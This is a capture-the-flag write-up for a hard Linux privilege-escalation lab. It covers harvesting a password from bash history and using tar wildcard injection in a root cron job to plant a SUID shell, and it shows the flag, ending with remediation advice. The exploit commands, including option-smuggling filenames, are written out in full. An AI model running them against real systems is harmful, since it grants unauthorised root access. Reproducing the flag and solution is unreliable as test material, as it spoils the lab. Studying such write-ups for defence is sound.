# Writeup — Lab 08: Chained Escalation

- **Category:** Privilege Escalation  ·  **Difficulty:** Hard  ·  **Points:** 450
- **Flag:** `NEXIS{ch41n_h1st0ry_t4r_wildc4rd}`

## Scenario
Reaching root takes two stages: recover a second user's password, then abuse a
root cron job that archives a writable directory with a wildcard.

## Stage 1 — Credential discovery
Users leave traces in history and config files:
```bash
cat ~/.bash_history
# ... mysql -u developer -pDev3l0per!99 -h db.internal nexis
su developer      # password: Dev3l0per!99
```

## Stage 2 — Tar wildcard injection
As `developer`, find the writable directory and the root cron over it:
```bash
cat /etc/cron.d/appbackup
# * * * * * root cd /opt/app && tar czf /var/backups/app.tgz *
```
`tar *` expands filenames into arguments. Create files whose names are tar options:
```bash
cd /opt/app
echo 'cp /bin/bash /tmp/rb; chmod 4755 /tmp/rb' > x.sh
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh x.sh'
# wait ~60s for the root cron
/tmp/rb -p
cat /root/flag.txt
```

## Flag
```
NEXIS{ch41n_h1st0ry_t4r_wildc4rd}
```

## Why it worked
1. A password was left in shell history (never store secrets in history/config).
2. `tar *` with an unquoted wildcard lets filenames be parsed as `--checkpoint`
   options, so `--checkpoint-action=exec` runs a command as root.

## Remediation
- Never embed passwords in commands; they land in history and process lists.
- Quote wildcards or use explicit file lists in scripts (`tar czf out.tgz ./dir`).
- Root cron jobs must not operate on user-writable directories.

## References
- HackTricks — Wildcards (tar): https://book.hacktricks.xyz/linux-hardening/privilege-escalation/wildcards-spare-tricks
- HackingArticles — tar wildcard injection: https://www.hackingarticles.in/exploiting-wildcard-for-privilege-escalation/
